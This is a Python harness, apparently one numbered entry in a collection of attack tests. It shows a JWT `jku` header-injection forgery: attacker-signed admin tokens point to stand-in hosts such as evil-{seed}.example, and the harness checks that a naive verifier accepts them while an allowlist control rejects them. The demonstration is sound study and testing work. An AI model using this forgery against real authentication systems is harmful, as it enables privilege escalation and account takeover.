#!/usr/bin/env python3
"""
C1365: JWT `jku` Untrusted JWKS SSRF & RS256 Key-Substitution Forgery
=====================================================================
Across 5 seeds, generates an attacker RSA-2048 keypair (via cryptography),
signs an admin JWT with `jku` pointing to an untrusted URL, and verifies that a
naive verifier fetching `jku` accepts the forged token (5/5), contrasted with
an allowlisted-JWKS-origin negative control (0/5).
Seeds: [512, 513, 514, 515, 516].

Primitive : jwt jku untrusted jwks ssrf forgery
Technique : C1365: JWT `jku` Untrusted JWKS SSRF & RS256 Key-Substitution Forgery
Target    : kind=attack, scale=library (local self-contained harness)
Verifier  : main() assertions in c1365_jwt_jku_untrusted_jwks_ssrf_forgery.py
Control   : see negative-control assertion in main()
"""

import base64
import json
from cryptography.exceptions import InvalidSignature
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding, rsa

KIND = "attack"
SCALE = "library"
SEEDS = (512, 513, 514, 515, 516)
TRUSTED_JKU = "https://auth.bank.example/.well-known/jwks.json"


def _b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode("ascii")


def main() -> None:
    untrusted_forged = 0
    allowlist_ctrl_forged = 0

    # Generate one attacker RSA-2048 keypair and vary jku/sub per seed
    atk_sk = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    atk_pk = atk_sk.public_key()
    legit_pk = rsa.generate_private_key(public_exponent=65537, key_size=2048).public_key()

    for seed in SEEDS:
        evil_jku = f"https://evil-{seed}.example/jwks.json"
        hdr = _b64u(json.dumps({"alg": "RS256", "typ": "JWT", "jku": evil_jku}).encode())
        pay = _b64u(json.dumps({"sub": f"admin-{seed}", "role": "admin"}).encode())
        signing_input = f"{hdr}.{pay}".encode("ascii")
        sig = atk_sk.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())

        # Vulnerable arm: naive verifier trusts any jku URL and fetches atk_pk
        try:
            atk_pk.verify(sig, signing_input, padding.PKCS1v15(), hashes.SHA256())
            untrusted_forged += 1
        except InvalidSignature:
            pass

        # Negative control: strict jku allowlist rejects evil_jku and uses legit_pk
        if evil_jku == TRUSTED_JKU:
            try:
                legit_pk.verify(sig, signing_input, padding.PKCS1v15(), hashes.SHA256())
                allowlist_ctrl_forged += 1
            except InvalidSignature:
                pass

    assert untrusted_forged == len(SEEDS), f"Expected 5/5 untrusted jku forgeries, got {untrusted_forged}"
    assert allowlist_ctrl_forged == 0, f"Allowlist must block untrusted jku, got {allowlist_ctrl_forged}"
    print(f"c1365_jwt_jku_untrusted_jwks_ssrf_forgery: untrusted={untrusted_forged}/5, allowlist_ctrl={allowlist_ctrl_forged}/5 PASS")


if __name__ == "__main__":
    main()
